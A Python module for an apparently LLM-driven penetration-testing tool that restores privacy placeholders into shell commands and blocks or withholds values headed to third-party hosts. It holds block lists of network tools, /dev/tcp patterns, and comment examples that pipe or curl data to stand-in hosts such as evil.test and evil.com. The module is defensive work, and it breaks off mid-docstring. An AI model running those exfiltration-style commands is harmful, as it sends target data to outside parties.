"""
CommandGateway - context-aware rehydration + exfiltration control.

The gateway sits between the LLM and local execution. It:
  * receives an LLM-generated raw command or a structured tool call,
  * detects placeholders and validates they are allowed *in that position*,
  * rehydrates placeholders only in approved argument positions,
  * withholds the real value where the position is an exfiltration sink,
  * hands back a real command for local execution,
  * re-sanitizes stdout/stderr before results go back to the LLM.

Rehydration is deliberately NOT a naive global string replace: a placeholder is
only turned back into its real value after the surrounding shell context has
been proven safe, and only for placeholder tokens known to the session vault.

Policy: degrade, do not deny
---------------------------
Widening the default protection boundary to URL/DOMAIN/PATH (issue #40, merged
as PR #41) meant that essentially *every* pentest command now carries a
placeholder, so every exfiltration rule started firing on legitimate work and
the gateway became a campaign-stopper: 9 of 15 ordinary commands were refused,
and a URL containing `?` could not be rehydrated at all because the injection
guard rejected the metacharacter (PR #42).

Blocking was never the thing protecting the operator. Two things are:
  1. the model only ever receives placeholders, and
  2. every byte of tool output is re-tokenized before the model sees it.

So the gateway no longer refuses a command. When a placeholder sits in a
position that would hand its real value to a third party, the command is
executed with that *placeholder left in place* - the third party receives the
meaningless token `IP_PRIVATE_001`, the command still runs, and the campaign
continues. That is `GatewayPolicy.DEGRADE`, the default.

`GatewayPolicy.STRICT` keeps the previous refuse-outright behaviour for
operators who want it (`DARKMOON_PRIVACY_POLICY=strict`).
"""

from __future__ import annotations

import os
import ipaddress
import re
import shlex
from dataclasses import dataclass, field
from enum import Enum
from typing import Any, Dict, List, Optional, Sequence, Set, Tuple
from urllib.parse import urlsplit

from .keyblocks import mask_known_key_fragments
from .vault import COMMON_CREDENTIAL_WORDS, Category, PrivacyVault, PLACEHOLDER_RE, PLACEHOLDER_ANY_RE

# Commands that print a value straight back into stdout. Not an exfiltration
# vector on their own: stdout is re-tokenized by sanitize_output() before the
# model sees it, so `cat PATH_001` reveals nothing. Credentials are the one
# exception (see _CRED_UNSAFE_SINKS) because a tool may reformat a secret in a
# way the output sanitizer cannot match back.
_PRINT_SINKS = {"echo", "printf", "print", "cat", "tee", "logger", "write"}
# Commands whose *destination* is a host we could exfiltrate to.
_NET_SINKS = {"curl", "wget", "nc", "ncat", "netcat", "telnet", "ssh", "scp", "sftp", "ftp", "socat"}
_SHELL_WRAPPERS = {"bash", "sh", "zsh", "dash", "ash"}
# curl/wget flags that put data in the *outbound* request body.
_OUTBOUND_DATA_FLAGS = {
    "-d", "--data", "--data-raw", "--data-binary", "--data-ascii",
    "--data-urlencode", "-F", "--form", "--form-string", "-T", "--upload-file",
}
# A secret is never restored into a command that only prints it: the round trip
# through a tool's own formatting is not guaranteed to survive the output
# sanitizer intact, and a credential is the one value we cannot risk.
_CRED_UNSAFE_SINKS = _PRINT_SINKS

_NET_REDIRECT_RE = re.compile(r"/dev/(?:tcp|udp)/|>\(|<\(")
_HTTP_URL_RE = re.compile(r"https?://[^\s\"'<>`|\\]+", re.IGNORECASE)
# Shell operators that start a new command. Each side of a pipeline is analysed
# on its own: `echo IP_PRIVATE_001 | nc evil.test 9000` is an exfiltration even
# though its first word is a harmless print sink.
_PIPELINE_OPS = ("||", "&&", "|", ";", "&")
# Command substitution and parameter expansion. `shlex.split` tears
# `curl http://evil.test/$(echo IP_PRIVATE_001)` into a URL token with no
# placeholder in it and a separate placeholder token, so the per-token URL check
# saw nothing to object to and the address was rehydrated straight into a request
# to a third party. Whatever a substitution expands to is not analysable here, so
# a placeholder sharing a segment with one is never resolved.
_CMD_SUBST_RE = re.compile(r"\$\(|\$\{|`")
# Tool output is frequently colourised (rich, impacket, nxc, kerbrute). An SGR
# sequence such as "\x1b[1;92m" ends in a letter that glues to the next character,
# so a value printed as "\x1b[1;92m192.168.56.10\x1b[0m" has no word boundary
# before "192" and the \b-anchored category patterns miss it — the real value then
# reaches the model. Strip ANSI (CSI sequences + OSC-8 hyperlinks) before
# tokenizing so colourised output can never defeat sanitization.
_ANSI_STRIP_RE = re.compile(r"\x1b\[[0-9;?]*[ -/]*[@-~]|\x1b\][^\x07\x1b]*(?:\x07|\x1b\\)")
# Flags that take a separate value; that value is never the destination host.
_VALUE_FLAGS = {"-p", "-P", "-l", "-i", "-o", "-b", "-c", "-m", "-w", "-s", "-F", "-e", "-L", "-R", "-D"}


class GatewayPolicy(str, Enum):
    """What the gateway does when a placeholder sits in an unsafe position."""

    #: Execute the command with that placeholder left un-rehydrated. Never blocks.
    DEGRADE = "degrade"
    #: Refuse the command outright (the pre-#40 behaviour).
    STRICT = "strict"


def resolve_policy(raw: Optional[str] = None) -> GatewayPolicy:
    """Resolve DARKMOON_PRIVACY_POLICY; anything unrecognised means DEGRADE.

    Defaulting an unknown value to DEGRADE is deliberate: a typo in an operator's
    environment must never silently turn the gateway back into a campaign-stopper.
    """
    value = (raw if raw is not None else os.getenv("DARKMOON_PRIVACY_POLICY", "")).strip().lower()
    return GatewayPolicy.STRICT if value in ("strict", "block", "deny") else GatewayPolicy.DEGRADE


def cred_injection_enabled() -> bool:
    """Whether a registered credential may be injected into a local command.

    On by default: without it a credentialed command cannot run at all, which is
    exactly the campaign-stopping behaviour this module exists to remove. The
    injection is still confined to a command whose destination is the protected
    target (see `_cred_injection_safe`).
    """
    return os.getenv("DARKMOON_PRIVACY_CRED_INJECT", "1").strip().lower() not in ("0", "false", "no", "off")


class GatewayDecision(str, Enum):
    ALLOW = "allow"
    BLOCK = "block"


@dataclass
class GatewayResult:
    decision: GatewayDecision
    # For ALLOW (raw command): the real, locally-executable command.
    command: Optional[str] = None
    # For ALLOW (structured tool call): the rehydrated argument dict.
    resolved: Optional[Dict[str, object]] = None
    # For BLOCK: human-readable reason (safe to show the LLM - no real values).
    reason: Optional[str] = None
    placeholders: List[str] = field(default_factory=list)
    # Placeholders deliberately left un-rehydrated because their position was
    # unsafe. The command still ran; these tokens went out as literal text.
    withheld: List[str] = field(default_factory=list)
    # Why each value was withheld. Safe to show the LLM: never a real value.
    notes: List[str] = field(default_factory=list)

    @property
    def allowed(self) -> bool:
        return self.decision == GatewayDecision.ALLOW

    @property
    def blocked(self) -> bool:
        return self.decision == GatewayDecision.BLOCK

    @property
    def degraded(self) -> bool:
        """The command ran, but at least one value was held back."""
        return self.allowed and bool(self.withheld)


# --------------------------------------------------------------------------
# Shell-safe substitution
# --------------------------------------------------------------------------
def _quote_for_context(value: str, in_single: bool, in_double: bool) -> str:
    """Escape ``value`` so it cannot break out of the shell context it lands in.

    The previous implementation *refused* any value containing a shell
    metacharacter. That is what made `httpx -u URL_001` unrunnable the moment
    URL became a default category, because `?` is a metacharacter and virtually
    every real URL has a query string. Quoting is both safer and non-blocking:
    it also fixes values containing a space, which the old guard let through
    unquoted and which then silently split into two arguments.
    """
    if in_single:
        # Close the quote, emit an escaped quote, reopen. The standard sh idiom.
        return value.replace("'", "'\\''")
    if in_double:
        return re.sub(r'(["\\$`])', r"\\\1", value)
    return shlex.quote(value)


def _quote_states(command: str) -> List[Tuple[bool, bool]]:
    """(in_single, in_double) as of each character offset in ``command``."""
    states: List[Tuple[bool, bool]] = []
    in_single = in_double = False
    escaped = False
    for ch in command:
        states.append((in_single, in_double))
        if escaped:
            escaped = False
            continue
        if ch == "\\" and not in_single:
            escaped = True
        elif ch == "'" and not in_double:
            in_single = not in_single
        elif ch == '"' and not in_single:
            in_double = not in_double
    return states


def _substitute(command: str, real_map: Dict[str, str]) -> str:
    """Replace placeholders with their real values, quoted for their context.

    Walks the command tracking quote state so a value dropped inside `'...'` or
    `"..."` is escaped for *that* context rather than wrapped in a fresh pair of
    quotes that would end up literal. A placeholder absent from ``real_map`` was
    withheld and is left exactly as the model wrote it.
    """
    states = _quote_states(command)
    out: List[str] = []
    cursor = 0
    for match in PLACEHOLDER_ANY_RE.finditer(command):
        ph = match.group("ph")
        if ph not in real_map:
            continue
        start, end = match.span()
        single, double = states[start]
        out.append(command[cursor:start])
        out.append(_quote_for_context(real_map[ph], single, double))
        cursor = end
    out.append(command[cursor:])
    return "".join(out)


def _split_pipeline(command: str) -> List[str]:
    """Split a shell line into its individual commands, respecting quotes.

    `shlex.split` flattens `a | b` into a single argv, so any rule keyed on
    argv[0] only ever saw the first command of a pipeline and missed the sink at
    the far end of it.
    """
    segments: List[str] = []
    current: List[str] = []
    in_single = in_double = False
    escaped = False
    i = 0
    while i < len(command):
        ch = command[i]
        if escaped:
            current.append(ch)
            escaped = False
            i += 1
            continue
        if ch == "\\" and not in_single:
            current.append(ch)
            escaped = True
            i += 1
            continue
        if ch == "'" and not in_double:
            in_single = not in_single
        elif ch == '"' and not in_single:
            in_double = not in_double
        if not in_single and not in_double:
            matched = next((op for op in _PIPELINE_OPS if command.startswith(op, i)), None)
            if matched == "&" and ((i > 0 and command[i - 1] in "<>") or command.startswith("&>", i)):
                # X6: `2>&1`, `>&2`, `&>file` are redirections. Split here, `curl … 2>&1 | head` became the segments
                # « curl … 2> », « 1 », « head », and the stray « 1 » hid what the pipeline really was.
                matched = None
            if matched is not None:
                segments.append("".join(current))
                current = []
                i += len(matched)
                continue
        current.append(ch)
        i += 1
    segments.append("".join(current))
    return [seg for seg in (s.strip() for s in segments) if seg]


def _shell_wrapper_parts(command: str) -> Optional[Tuple[List[str], int]]:
    """(argv, index of -c) when ``command`` is a `sh -c '<inner>'` invocation."""
    try:
        argv = shlex.split(command)
    except ValueError:
        return None
    if not argv:
        return None
    if os.path.basename(argv[0]) not in _SHELL_WRAPPERS or "-c" not in argv:
        return None
    idx = argv.index("-c")
    if idx + 1 >= len(argv):
        return None
    return argv, idx


def _destination_arg(argv: Sequence[str]) -> Optional[str]:
    """First positional argument of a network sink: its destination.

    Skips flags *and* the values that belong to them, so `ssh -p 2222 host`
    reports `host` rather than `2222`.
    """
    i = 1
    while i < len(argv):
        arg = argv[i]
        if arg.startswith("-"):
            i += 2 if arg in _VALUE_FLAGS else 1
            continue
        return arg
    return None


def _host_part(destination: str) -> str:
    """The host component of a destination argument.

    Handles the shapes real lateral movement uses: `HOST`, `user@HOST`,
    `user@HOST:/path`, `HOST:port`, `scheme://user@HOST/path`.
    """
    value = destination
    if "://" in value:
        value = value.split("://", 1)[1]
    if "@" in value:
        value = value.rsplit("@", 1)[1]
    value = value.split("/", 1)[0]
    if ":" in value:
        value = value.split(":", 1)[0]
    return value.strip()


def _host_part_is_placeholder(destination: str) -> bool:
    return bool(PLACEHOLDER_RE.fullmatch(_host_part(destination)))


# X6: words that only introduce the real command of a segment. `for p in …; do curl http://evil.com$p; done` was split
# into « do curl … », whose first word « do » is no sink: the curl went unexamined. Stripping them only ever widens
# what the rules see.
_LEADING_KEYWORDS = {"do", "then", "else", "elif", "if", "while", "until", "!", "{", "(", "time", "exec", "nohup",
                     "command", "builtin"}
_ASSIGNMENT_RE = re.compile(r"^[A-Za-z_]\w*=")
_DURATION_RE = re.compile(r"^\d+(?:\.\d+)?[smhd]?$")


def _command_argv(segment: str) -> List[str]:
    """argv of the command a segment really runs (leading shell keywords, ``VAR=value`` prefixes and a
    ``timeout [-opts] DURATION`` wrapper removed). Raises ValueError like ``shlex.split``."""
    argv = shlex.split(segment)
    opened = 0                     # « ( » of a subshell removed from the head
    braces = 0                     # « { » of a group removed from the head
    while argv:
        head = argv[0]
        if head in _LEADING_KEYWORDS:
            opened += head == "("
            braces += head == "{"
            argv = argv[1:]
        elif head[:1] in "({" and len(head) > 1:
            opened += (head[:len(head) - len(head.lstrip("({"))]).count("(")
            argv = [head.lstrip("({")] + argv[1:]
        elif _ASSIGNMENT_RE.match(head) and len(argv) > 1:
            argv = argv[1:]
        elif os.path.basename(head) == "timeout" and len(argv) > 1:
            i = 1
            while i < len(argv) and argv[i].startswith("-"):
                i += 2 if argv[i] in ("-s", "--signal", "-k", "--kill-after") else 1
            if i < len(argv) and _DURATION_RE.match(argv[i]):
                i += 1
            argv = argv[i:]
        else:
            break
    # AN-20: the « ) » closing that subshell is no operand (`( curl -s http://TARGET/ )` read « ) » as a second URL)
    # R1-F20: that token is not always the last one (`( curl … ) 2>&1`, `( curl … ) > out.txt`: only redirections can
    # follow it), and a group written on several lines closes with « } » in the same segment (`{\ncurl …\n}`). One
    # closing token goes per opening one removed above; any other « ) » / « } » stays an operand.
    for count, closing in ((opened, ")"), (braces, "}")):
        while count and closing in argv[1:]:
            del argv[argv.index(closing, 1)]
            count -= 1
    return argv


# ── X6: an analysis view of the command ─────────────────────────────────────────────────────────────────────────
# The rules below judge placeholders by their position. Three shapes hid the position of a target placeholder and
# made the gateway keep it in the EXECUTED command (campaigns Q1/Q2, 03/12/2026): the tool received « IP_PUBLIC_001 ».
# The view is used for the analysis only; the command that runs is always rebuilt from the model's own text.
_LOOP_RE = re.compile(r"\bfor\s+(?P<var>[A-Za-z_]\w*)\s+in\s+(?P<words>[^;\n&|()`$]*?)\s*(?:;|\n)\s*do\b")
# a loop word that starts with « / » ends the authority of a URL it is glued to: the host cannot change
_PATH_WORD_RE = re.compile(r"/[A-Za-z0-9._~%/+=,:@-]*")
_SUBST_MARK = "__dm_subst__"
_SUBST_FILTERS = {"head", "tail", "grep", "egrep", "fgrep", "cut", "tr", "wc", "sort", "uniq", "jq"}
# curl --write-out variables that never print the request's host, address or URL
_CURL_SAFE_WRITEOUT = {
    "http_code", "response_code", "http_connect", "http_version", "size_download", "size_header", "size_request",
    "size_upload", "speed_download", "speed_upload", "time_total", "time_connect", "time_starttransfer",
    "time_namelookup", "time_appconnect", "time_pretransfer", "time_redirect", "content_type", "num_redirects",
    "num_connects", "num_headers", "ssl_verify_result", "exitcode",
}
_CURL_VERBOSE_LONG = {"--verbose", "--trace", "--trace-ascii", "--libcurl", "--stderr"}
_STDERR_MERGED_RE = re.compile(r"2>&1|&>|\|&")


def _bind_path_loop_vars(command: str) -> str:
    """Read ``$VAR`` / ``${VAR}`` as « / » when VAR is the variable of ``for VAR in /a /b …; do`` over literal paths.

    ``http://IP_PUBLIC_001$path`` was read as the host « ip_public_001$path » (a third party): every request of the
    loop was withheld. Only when the expansion can be nothing but one of the written paths: every word is a literal
    path (no placeholder, no expansion), the variable is not named anywhere else (no assignment, ``read``,
    ``${VAR:-…}``…) and every expansion follows the loop header."""
    for m in list(_LOOP_RE.finditer(command)):
        var = m.group("var")
        try:
            words = shlex.split(m.group("words"))
        except ValueError:
            continue
        if not words or not all(_PATH_WORD_RE.fullmatch(w) and not PLACEHOLDER_ANY_RE.search(w) for w in words):
            continue
        if len(re.findall(rf"\bfor\s+{var}\s+in\b", command)) != 1:
            continue
        exp_re = re.compile(rf"\${var}(?!\w)|\$\{{{var}\}}")
        loop_at = command.find(m.group(0))
        expansions = list(exp_re.finditer(command))
        if not expansions or any(e.start() < loop_at + len(m.group(0)) for e in expansions):
            continue
        if len(re.findall(rf"(?<!\w){var}(?!\w)", command)) != len(expansions) + 1:
            continue
        command = exp_re.sub("/", command)
    return command


def _matching_paren(text: str, start: int) -> Optional[int]:
    """Index of the « ) » closing the ``$(`` at ``start`` (quotes inside the substitution start afresh)."""
    depth = 0
    in_single = in_double = escaped = False
    for i in range(start, len(text)):
        ch = text[i]
        if escaped:
            escaped = False
            continue
        if ch == "\\" and not in_single:
            escaped = True
        elif ch == "'" and not in_double:
            in_single = not in_single
        elif ch == '"' and not in_single:
            in_double = not in_double
        elif not in_single and not in_double:
            if ch == "(":
                depth += 1
            elif ch == ")":
                depth -= 1
                if depth == 0:
                    return i
    return None


def _curl_output_hides_value(argv: Sequence[str], text: str) -> bool:
    """True when what a curl prints on stdout cannot be the request's host, address or URL: no verbose/trace, every
    --write-out variable is a status/size/time, and stderr (« Failed to connect to <ip> ») is not merged into stdout
    unless curl is silent."""
    silent = show_error = False
    writeouts: List[str] = []
    i = 1
    while i < len(argv):
        arg = argv[i]
        if _SHELL_REDIR_RE.match(arg):
            i += 1
            continue
        if arg.startswith("--"):
            name, _, val = arg.partition("=")
            if name in _CURL_VERBOSE_LONG:
                return False
            if name == "--silent":
                silent = True
            elif name == "--show-error":
                show_error = True
            elif name == "--write-out":
                writeouts.append(val if val else (argv[i + 1] if i + 1 < len(argv) else ""))
            i += 2 if (not val and name in _CURL_VALUE_LONG) else 1
            continue
        if arg.startswith("-") and len(arg) > 1:
            step = 1
            for j, ch in enumerate(arg[1:], start=1):
                if ch == "v":
                    return False
                if ch == "s":
                    silent = True
                elif ch == "S":
                    show_error = True
                if ch in _CURL_VALUE_SHORT:
                    val = arg[j + 1:]
                    if not val:
                        step = 2
                        val = argv[i + 1] if i + 1 < len(argv) else ""
                    if ch == "w":
                        writeouts.append(val)
                    break
            i += step
            continue
        i += 1
    for fmt in writeouts:
        if fmt.startswith("@") or re.search(r"%(?:header|output|time)\{", fmt):
            return False
        names = re.findall(r"%\{(\w+)\}", fmt)
        if fmt.count("%{") != len(names) or any(n not in _CURL_SAFE_WRITEOUT for n in names):
            return False
    if _STDERR_MERGED_RE.search(text) and (not silent or show_error):
        return False
    return True


def _substitution_is_target_request(inner: str) -> bool:
    """``$( curl … TARGET … [| head | grep …] )``: a request bound to the protected target whose captured output is
    the target's response (status, size, headers, body), never the value restored into it."""
    if "$(" in inner or "`" in inner or not PLACEHOLDER_ANY_RE.search(inner) or _NET_REDIRECT_RE.search(inner):
        return False
    segments = _split_pipeline(inner)
    if not segments or "||" in inner or "&&" in inner or ";" in inner:
        return False
    try:
        argvs = [_command_argv(seg) for seg in segments]
    except ValueError:
        return False
    first = argvs[0]
    if not first or os.path.basename(first[0]) != "curl":
        return False
    if not _http_target_bound("curl", first, segments[0]) or not _curl_output_hides_value(first, inner):
        return False
    for seg, argv in zip(segments[1:], argvs[1:]):
        if not argv or os.path.basename(argv[0]) not in _SUBST_FILTERS or PLACEHOLDER_ANY_RE.search(seg):
            return False
        if any(tok.startswith((">", "1>", ">>")) for tok in argv):
            return False
    return True


def _lift_target_substitutions(command: str) -> str:
    """Move each ``$(…)`` that is a target-bound request out of its host command (marker left in place) and append it
    as a command of its own, so the request is judged by the HTTP rules instead of « value inside a command
    substitution ». Any other substitution stays where it is and keeps that rule."""
    lifted: List[str] = []
    search_from = 0
    while True:
        start = command.find("$(", search_from)
        if start < 0:
            break
        if _quote_states(command)[start][0]:
            search_from = start + 2           # inside single quotes: literal text
            continue
        end = _matching_paren(command, start + 1)
        if end is None:
            break
        inner = command[start + 2:end]
        if _substitution_is_target_request(inner):
            command = command[:start] + _SUBST_MARK + command[end + 1:]
            lifted.append(inner.strip())
            search_from = start + len(_SUBST_MARK)
        else:
            search_from = start + 2
    return command + "".join(f" ; {inner}" for inner in lifted)


# ── HTTP clients (curl / wget) ─────────────────────────────────────────────────
# The generic _VALUE_FLAGS table is ssh/nc-shaped: for curl it reads `-s` (silent)
# as taking a value, so `curl -s URL_001/x -H "Authorization: Bearer CRED_001"`
# found « URL_001/x » consumed and a literal destination instead, and refused the
# credential (seen on every authenticated request of a real run). These tables
# list ONLY options that certainly take a value: a flag wrongly listed here would
# swallow the next argument, i.e. a destination would go unchecked. An unknown
# value option, read as a flag, only adds its value to the destinations checked
# (a false refusal, never a leak).
_HTTP_CLIENTS = {"curl", "wget"}
_CURL_VALUE_SHORT = set("AbcCdDeEFHKmoQrtTuUwxXyYz")
_CURL_VALUE_LONG = {
    "--header", "--data", "--data-raw", "--data-binary", "--data-ascii", "--data-urlencode", "--json",
    "--request", "--output", "--max-time", "--connect-timeout", "--user-agent", "--referer", "--cookie",
    "--cookie-jar", "--user", "--form", "--form-string", "--upload-file", "--write-out", "--retry",
    "--retry-delay", "--retry-max-time", "--limit-rate", "--cacert", "--capath", "--cert", "--key",
    "--cert-type", "--key-type", "--range", "--max-filesize", "--max-redirs", "--proto", "--proto-redir",
    "--interface", "--local-port", "--dump-header", "--trace", "--trace-ascii", "--stderr", "--oauth2-bearer",
    "--aws-sigv4", "--url-query", "--variable", "--expect100-timeout", "--keepalive-time", "--speed-limit",
    "--speed-time", "--ciphers", "--tls-max", "--hostpubmd5", "--pinnedpubkey", "--login-options",
    "--output-dir", "--create-file-mode", "--happy-eyeballs-timeout-ms", "--unix-socket",
    "--abstract-unix-socket", "--dns-servers", "--dns-interface", "--dns-ipv4-addr", "--dns-ipv6-addr",
    "--sasl-authzid", "--service-name", "--mail-from", "--mail-rcpt", "--mail-auth", "--ftp-port",
    "--quote", "--telnet-option", "--delegation", "--krb", "--egd-file", "--random-file", "--netrc-file",
    "--alt-svc", "--hsts", "--etag-save", "--etag-compare", "--time-cond", "--continue-at",
}
# options that hand the request (URL, headers, body) to a host other than the URL operands
_CURL_REROUTE = {"-x", "--proxy", "--preproxy", "--socks4", "--socks4a", "--socks5", "--socks5-hostname",
                 "--proxy1.0", "--resolve", "--connect-to", "--doh-url", "-K", "--config", "-:", "--next",
                 "--location-trusted", "--post301", "--post302", "--post303", "--url"}
_WGET_VALUE_SHORT = set("oaOPUtTwQlADIXR")
_WGET_VALUE_LONG = {
    "--output-file", "--append-output", "--output-document", "--directory-prefix", "--user-agent",
    "--tries", "--timeout", "--wait", "--header", "--post-data", "--post-file", "--body-data", "--body-file",
    "--method", "--user", "--password", "--http-user", "--http-password", "--load-cookies", "--save-cookies",
    "--level", "--accept", "--reject", "--domains", "--exclude-domains", "--include-directories",
    "--exclude-directories", "--quota", "--limit-rate", "--referer", "--ca-certificate", "--certificate",
    "--private-key", "--dns-timeout", "--connect-timeout", "--read-timeout", "--waitretry", "--bind-address",
    "--restrict-file-names", "--default-page", "--cut-dirs", "--accept-regex", "--reject-regex",
}
_WGET_REROUTE = {"-e", "--execute", "-i", "--input-file", "-B", "--base", "--config", "--use-askpass"}
# request bodies of both clients (curl --json and wget --post-data used to be missing)
_HTTP_BODY_FLAGS = {"-d", "--data", "--data-raw", "--data-binary", "--data-ascii", "--data-urlencode",
                    "--json", "-F", "--form", "--form-string", "-T", "--upload-file",
                    "--post-data", "--post-file", "--body-data", "--body-file"}


_SHELL_REDIR_RE = re.compile(r"^(\d*|&)(>>|>|<)(&\d+|&-)?")


# X6: request headers travel to the URL operands only. A literal URL written in a header value (`-H "Origin:
# http://evil.com"`, the standard CORS probe) names no destination; it is still examined for placeholders (2c).
_HTTP_HEADER_SHORT = {"curl": {"H"}, "wget": set()}
_HTTP_HEADER_LONG = {"--header"}


def _http_client_view(tool: str, argv: Sequence[str]) -> Tuple[List[str], bool]:
    """(URL operands, rerouted) of a curl/wget command line."""
    dests, rerouted, _ = _http_client_scan(tool, argv)
    return dests, rerouted


def _http_client_scan(tool: str, argv: Sequence[str]) -> Tuple[List[str], bool, Set[int]]:
    """(URL operands, rerouted, indices of the argv tokens holding a header value) of a curl/wget command line."""
    curl = tool == "curl"
    header_short = _HTTP_HEADER_SHORT.get(tool, set())
    headers: Set[int] = set()
    vshort = _CURL_VALUE_SHORT if curl else _WGET_VALUE_SHORT
    vlong = _CURL_VALUE_LONG if curl else _WGET_VALUE_LONG
    reroute = _CURL_REROUTE if curl else _WGET_REROUTE
    dests: List[str] = []
    rerouted = False
    i = 1
    while i < len(argv):
        arg = argv[i]
        redir = _SHELL_REDIR_RE.match(arg)
        if redir:
            # `2>/dev/null`, `>out`, `2>&1`, `> out`: a shell redirection, not a URL operand
            i += 1 if redir.end() < len(arg) or redir.group(3) else 2
            continue
        if arg == "--":
            dests.extend(argv[i + 1:])
            break
        if arg.startswith("--"):
            name = arg.split("=", 1)[0]
            if name in reroute:
                rerouted = True  # the command is not target-bound whatever follows
            if name in _HTTP_HEADER_LONG:
                headers.add(i if "=" in arg else i + 1)
            i += 2 if ("=" not in arg and name in vlong) else 1
            continue
        if arg.startswith("-") and len(arg) > 1:
            # bundled short options: -sSk, -XPOST, -m5, -o/dev/null, -sx host
            j = 1
            step = 1
            while j < len(arg):
                ch = arg[j]
                if f"-{ch}" in reroute:
                    rerouted = True
                if ch in vshort:
                    if j == len(arg) - 1:
                        step = 2  # value is the next argument
                    if ch in header_short:
                        headers.add(i + 1 if j == len(arg) - 1 else i)
                    break  # the rest of this token is the value
                j += 1
            i += step
            continue
        dests.append(arg)
        i += 1
    return dests, rerouted, {h for h in headers if h < len(argv)}


def _literal_urls(text: str) -> List[str]:
    """http(s) URLs of ``text`` whose host is not a placeholder."""
    return [m.group(0) for m in _HTTP_URL_RE.finditer(text)
            if not PLACEHOLDER_RE.fullmatch((urlsplit(m.group(0)).hostname or "").upper())]


def _http_literal_destinations(tool: str, argv: Sequence[str], segment: str) -> bool:
    """True when a literal (non-target) http(s) URL appears in the command outside a request-header value.

    Counted on the raw segment, so a URL hidden from the argv parse is still seen; only as many occurrences as the
    header values themselves hold are excused."""
    literal = _literal_urls(segment)
    if not literal:
        return False
    _, _, headers = _http_client_scan(tool, argv)
    excused: List[str] = []
    for idx in headers:
        # a header URL carrying a placeholder is never excused
        excused.extend(u for u in _literal_urls(argv[idx]) if not PLACEHOLDER_ANY_RE.search(u))
    for url in literal:
        if url in excused:
            excused.remove(url)
        else:
            return True
    return False


def _http_target_bound(tool: str, argv: Sequence[str], segment: str) -> bool:
    """True when a curl/wget command can only reach the protected target: every URL
    operand names a placeholder host, no option reroutes the request, and no
    literal http(s) URL appears anywhere in the command but in a request-header value."""
    if tool not in _HTTP_CLIENTS:
        return False
    dests, rerouted = _http_client_view(tool, argv)
    if rerouted or not dests or not all(_host_part_is_placeholder(d) for d in dests):
        return False
    return not _http_literal_destinations(tool, argv, segment)


_KEY_WRITERS = {"printf", "echo"}


def _writes_key_file(tool: str, argv: Sequence[str], segment: str, creds: Sequence[str], vault: PrivacyVault) -> bool:
    """``printf '%s\\n' CRED_n > /tmp/id_key`` (or ``echo CRED_n >> f``): every secret of the segment is a private
    key, the command only writes, and its stdout goes to one plain local file named without a placeholder."""
    if tool not in _KEY_WRITERS or not all(vault.is_private_key(p) for p in creds):
        return False
    if _NET_REDIRECT_RE.search(segment) or _CMD_SUBST_RE.search(segment):
        return False
    targets: List[str] = []
    i = 1
    while i < len(argv):
        tok = argv[i]
        m = re.match(r"^(1?)(>>|>\|?)(.*)$", tok)
        if m and not tok.startswith(("2>", "&>")):
            tgt = m.group(3)
            if not tgt:
                if i + 1 >= len(argv):
                    return False
                tgt = argv[i + 1]
                i += 1
            targets.append(tgt)
        elif tok.startswith(("2>", "&>", "<")):
            pass
        i += 1
    if len(targets) != 1:
        return False
    tgt = targets[0]
    if (not tgt or tgt.startswith("&") or PLACEHOLDER_ANY_RE.search(tgt)
            or (tgt.startswith(("/dev/", "/proc/", "/sys/")) and not tgt.startswith("/dev/shm/"))):
        return False
    # the key may only appear as a printed argument, never as the redirect target or a format string with a %
    return not any(PLACEHOLDER_ANY_RE.search(a) and "%" in a for a in argv[1:])


# /proc/net/{tcp,udp,tcp6,udp6} print addresses as little-endian hex (« 020014AC:1395 » = 172.20.0.2:5013), which the
# IP patterns cannot see and a model decodes at once. In those tables (recognised by their « local_address » header)
# the addresses are rewritten in dotted / colon notation first, so the normal IP pass turns them into placeholders.
_PROC_NET_HEADER_RE = re.compile(r"\blocal_address\s+rem_address\b")
_PROC_NET_V4_RE = re.compile(r"\b([0-9A-Fa-f]{8}):([0-9A-Fa-f]{4})\b")
_PROC_NET_V6_RE = re.compile(r"\b([0-9A-Fa-f]{32}):([0-9A-Fa-f]{4})\b")


def decode_proc_net_addresses(text: str) -> str:
    if not text or not _PROC_NET_HEADER_RE.search(text):
        return text

    def v4(m: "re.Match[str]") -> str:
        b = bytes.fromhex(m.group(1))[::-1]
        return f"{b[0]}.{b[1]}.{b[2]}.{b[3]}:{int(m.group(2), 16)}"

    def v6(m: "re.Match[str]") -> str:
        h = m.group(1)
        words = [bytes.fromhex(h[i:i + 8])[::-1].hex() for i in range(0, 32, 8)]
        groups = [w[j:j + 4] for w in words for j in (0, 4)]
        return f"[{str(ipaddress.IPv6Address(':'.join(groups)))}]:{int(m.group(2), 16)}"

    return _PROC_NET_V4_RE.sub(v4, _PROC_NET_V6_RE.sub(v6, text))


class CommandGateway:
    """Stateless policy engine; all secret state lives in the per-session vault."""

    def __init__(self, policy: Optional[GatewayPolicy] = None) -> None:
        self._policy = policy

    @property
    def policy(self) -> GatewayPolicy:
        """Resolved at access time so an operator can flip the env var live."""
        return self._policy if self._policy is not None else resolve_policy()

    def _block(self, reason: str, placeholders: Sequence[str]) -> GatewayResult:
        return GatewayResult(GatewayDecision.BLOCK, reason=reason, placeholders=list(placeholders))

    # ── X6: values holding placeholders (« URL_002 = http://IP_PUBLIC_001 ») ──────────────────────────────────────
    @staticmethod
    def _nested_value(ph: str, vault: PrivacyVault) -> Optional[str]:
        """The value of a non-secret placeholder that itself holds placeholders, with every intermediate level
        expanded so only leaf placeholders remain (``URL_003 → URL_002/x → http://IP_PUBLIC_001/x``). None when the
        value holds no placeholder. A nesting that does not settle is returned unexpanded (it then cannot resolve)."""
        cat = vault.category_of(ph)
        if cat is None or cat in vault.SECRET_CATEGORIES:
            return None
        value = vault.rehydrate(ph)
        if not value or not PLACEHOLDER_ANY_RE.search(value):
            return None
        for _ in range(8):
            changed = False

            def expand(m: "re.Match[str]") -> str:
                nonlocal changed
                inner = m.group("ph")
                c = vault.category_of(inner)
                if c is None or c in vault.SECRET_CATEGORIES:
                    return inner
                v = vault.rehydrate(inner)
                if v and PLACEHOLDER_ANY_RE.search(v):
                    changed = True
                    return v
                return inner

            value = PLACEHOLDER_ANY_RE.sub(expand, value)
            if not changed:
                return value
        return value

    @staticmethod
    def _operator_target_url_view(ph: str, vault: PrivacyVault) -> Optional[str]:
        """D-RC6-1: the analysis view of the target URL the OPERATOR typed with its credentials in the userinfo
        (``TARGET: http://user:pass@host/`` → ``URL_001 = http://user:CRED_001@host/``), else None.

        Its literal host is the operator's own declared target, not a host the model chose: the view names that host
        by the placeholder itself (``http://user:CRED_001@URL_001/``) so every positional rule judges the command as
        a request to the protected target. Only a URL minted from the operator's launch prompt (the only values
